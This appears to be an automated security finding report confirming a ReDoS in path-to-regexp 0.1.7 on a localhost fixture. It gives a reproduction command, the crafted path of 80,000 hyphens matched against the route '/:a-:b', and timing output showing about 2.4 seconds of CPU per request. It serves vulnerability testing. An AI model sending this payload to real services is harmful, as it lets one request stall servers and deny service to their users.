Security finding owasp-011-finding (full report)
Title: ReDoS in path-to-regexp (component fixture)
Vulnerability class: other
Target: localhost
Endpoint / component: CLI app.js: path-to-regexp route matching
Severity: medium
Verdict: confirmed
Proof of concept:
  Reproduction: cd <build> && ATTACK_N=80000 node app.js (matches the path '/' + '-' x 80000 + '/x' against the route "/:a-:b")
  Observed side effect: ReDoS CONFIRMED: one crafted path held the CPU for 2383 ms (benign path: 0 ms).
  Tool: single-target PoC via GuardedRunner
  Evidence:
    -- Benign path '/london-paris':
    version=0.1.7 route="/:a-:b" regex=/^\/(?:([^\/]+?))-(?:([^\/]+?))\/?$/i
    inputLen=13 match=true elapsed_ms=0.0
    -- Malicious path '/' + '-'x80000 + '/x':
    version=0.1.7 route="/:a-:b" regex=/^\/(?:([^\/]+?))-(?:([^\/]+?))\/?$/i
    inputLen=80003 match=false elapsed_ms=2382.5
    >>> ReDoS CONFIRMED: one crafted path held the CPU for 2383 ms (benign path: 0 ms).
